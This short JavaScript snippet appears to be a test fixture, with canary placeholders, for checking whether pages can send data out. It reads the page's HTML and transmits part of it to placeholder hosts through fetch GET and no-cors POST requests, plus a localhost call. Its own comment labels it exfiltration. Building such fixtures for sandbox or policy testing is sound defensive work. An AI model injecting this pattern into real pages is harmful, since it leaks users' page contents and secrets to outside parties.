// Exfiltrate page data with fetch (GET + POST, no-cors).
const leak = encodeURIComponent(document.documentElement.outerHTML.slice(0, 200));
fetch('__CANARY__/fetch?d=' + leak).catch(() => {});
fetch('__CANARY__/fetch-post', {method: 'POST', body: 'secret=' + leak, mode: 'no-cors'}).catch(() => {});
fetch('http://localhost:__CANARY_PORT__/fetch-localhost').catch(() => {});
